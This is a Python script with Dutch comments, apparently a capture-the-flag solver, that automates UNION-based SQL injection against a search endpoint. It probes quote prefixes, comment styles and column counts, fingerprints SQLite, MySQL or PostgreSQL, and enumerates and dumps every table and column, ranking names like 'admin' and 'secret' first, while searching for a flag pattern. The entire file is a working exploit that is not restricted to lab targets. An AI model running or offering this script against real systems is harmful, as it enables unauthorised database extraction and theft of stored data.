#!/usr/bin/env python3
"""
sqli_search.py - UNION-based SQL-injectie tegen een zoek-API, op NIEUWE targets.
Geen externe libs (urllib).

Gebruik:  python3 sqli_search.py "http://host:port/search" [--param q] [-v]
Diagnose: python3 sqli_search.py "http://host:port/search" --debug
          (toont de ruwe server-antwoorden op een paar probes; plak dit als het faalt)

Idee: de query is iets als  SELECT naam, beschrijving FROM products WHERE naam LIKE '%<q>%'.
Sluit <q>, hang er een UNION SELECT aan, en de server geeft JOUW data terug in de
zichtbare kolommen -> zo trek je de flag uit een andere tabel.
"""
import sys, re, json, argparse, urllib.parse, urllib.request

FLAGRE=re.compile(r"(cns|CTF|flag)\{[^}]*\}")
MARK="zQx9"
SQLERR=re.compile(r"sql|syntax|sqlite|mysql|postgre|ORA-|unterminated|near \"",re.I)

def get(base,param,payload,timeout=10):
    # spaties als %20 (niet +), alles netjes encoden
    url=base+"?"+param+"="+urllib.parse.quote(payload,safe="")
    try:
        with urllib.request.urlopen(url,timeout=timeout) as r: return r.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        try: return e.read().decode("utf-8","replace")
        except Exception: return f"__HTTP__{e.code}"
    except Exception as e: return f"__ERR__{e}"

PREFIXES=["%'","'","')","%') ","\"","%\"","'))","%'))",""]
COMMENTS=["-- -","-- ","#","-- ","/*"]

def try_payload(base,param,pre,com,cols):
    payload=f"{pre} UNION SELECT {cols} {com}"
    return get(base,param,payload)

def find_context(base,param,vb):
    # ronde 1: markers in ALLE kolommen (werkt bij lakse DBs, SQLite/MySQL)
    for pre in PREFIXES:
        for com in COMMENTS:
            for n in range(1,13):
                cols=",".join(f"'{MARK}{i}{MARK}'" for i in range(n))
                body=try_payload(base,param,pre,com,cols)
                hits=[i for i in range(n) if f"{MARK}{i}{MARK}" in body]
                if hits:
                    if vb: print(f"[*] context: prefix={pre!r} comment={com!r} kolommen={n} zichtbaar={hits}")
                    return pre,com,n,hits
    # ronde 2: marker in ÉÉN kolom, rest NULL (werkt bij strict-getypte DBs, PostgreSQL)
    for pre in PREFIXES:
        for com in COMMENTS:
            for n in range(1,13):
                for pos in range(n):
                    cols=",".join(f"'{MARK}{pos}{MARK}'" if i==pos else "NULL" for i in range(n))
                    body=try_payload(base,param,pre,com,cols)
                    if f"{MARK}{pos}{MARK}" in body:
                        if vb: print(f"[*] context (strict): prefix={pre!r} comment={com!r} kolommen={n} zichtbaar=[{pos}]")
                        return pre,com,n,[pos]
    return None

def extract(base,param,ctx,expr):
    pre,com,n,hits=ctx; p=hits[0]
    cols=[f"({expr})" if i==p else "NULL" for i in range(n)]
    body=try_payload(base,param,pre,com,",".join(cols))
    try:
        data=json.loads(body); vals=[]
        def walk(o):
            if isinstance(o,dict): [walk(v) for v in o.values()]
            elif isinstance(o,list): [walk(v) for v in o]
            elif isinstance(o,str): vals.append(o)
        walk(data); return vals
    except Exception:
        return [body]

def debug(base,param):
    probes=[("normaal","a"),("quote","'"),("twee quotes","''"),
            ("OR 1=1","x' OR '1'='1"),("union 2","%' UNION SELECT 'A','B'-- -"),
            ("union 3","%' UNION SELECT 'A','B','C'-- -")]
    for name,p in probes:
        body=get(base,param,p)
        print(f"\n--- {name}  (q={p!r}) ---\n{body[:400]}")

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("url"); ap.add_argument("--param",default="q")
    ap.add_argument("-v","--verbose",action="store_true")
    ap.add_argument("--debug",action="store_true")
    a=ap.parse_args()
    base=a.url
    if a.debug: debug(base,a.param); return
    ctx=find_context(base,a.param,a.verbose)
    if not ctx:
        print("[-] geen UNION-injectie gevonden. Draai met --debug en stuur de output door."); return
    pre,com,n,hits=ctx
    print(f"[+] injecteerbaar: prefix={pre!r}, {n} kolommen, zichtbare kolom index {hits[0]}")

    probes={"sqlite":"sqlite_version()","mysql":"@@version","postgres":"version()"}
    dbms=None
    for name,expr in probes.items():
        joined=" ".join(x for x in extract(base,a.param,ctx,expr) if isinstance(x,str))
        if name in ("sqlite","mysql") and re.search(r"\d+\.\d+\.\d+",joined): dbms=name;break
        if name=="postgres" and "PostgreSQL" in joined: dbms="postgres";break
    print(f"[+] DBMS: {dbms or 'onbekend -> SQLite-aannames'}")
    dbms=dbms or "sqlite"

    if dbms=="sqlite":
        tables_expr="(SELECT group_concat(name,'|') FROM sqlite_master WHERE type='table')"
        cols_expr=lambda t:f"(SELECT group_concat(name,'|') FROM pragma_table_info('{t}'))"
        dump=lambda t,c:f"(SELECT group_concat({c},'~') FROM {t})"
    elif dbms=="mysql":
        tables_expr="(SELECT group_concat(table_name SEPARATOR '|') FROM information_schema.tables WHERE table_schema=database())"
        cols_expr=lambda t:f"(SELECT group_concat(column_name SEPARATOR '|') FROM information_schema.columns WHERE table_name='{t}')"
        dump=lambda t,c:f"(SELECT group_concat({c} SEPARATOR '~') FROM {t})"
    else:
        tables_expr="(SELECT string_agg(table_name,'|') FROM information_schema.tables WHERE table_schema=current_schema())"
        cols_expr=lambda t:f"(SELECT string_agg(column_name,'|') FROM information_schema.columns WHERE table_name='{t}')"
        dump=lambda t,c:f"(SELECT string_agg({c}::text,'~') FROM {t})"

    raw=extract(base,a.param,ctx,tables_expr)
    tables=[x for v in raw if isinstance(v,str) for x in v.split("|")]
    tables=[t for t in dict.fromkeys(tables) if t and t!="NULL" and MARK not in t]
    print(f"[+] tabellen: {tables}")

    score=lambda name:0 if re.search(r"flag|secret|ctf|hidden|admin",name,re.I) else 1
    for t in sorted(tables,key=score):
        cv=extract(base,a.param,ctx,cols_expr(t))
        cols=[c for v in cv if isinstance(v,str) for c in v.split("|") if c and c!="NULL" and MARK not in c]
        for c in sorted(cols,key=score):
            for v in extract(base,a.param,ctx,dump(t,c)):
                for part in str(v).split("~"):
                    m=FLAGRE.search(part)
                    if m: print(f"\n[+] FLAG (in {t}.{c}): {m.group(0)}"); return
        if a.verbose: print(f"    {t}: {cols}")
    print("\n[-] geen flag in de dumps; draai met -v om tabellen/kolommen te zien.")

if __name__=="__main__": main()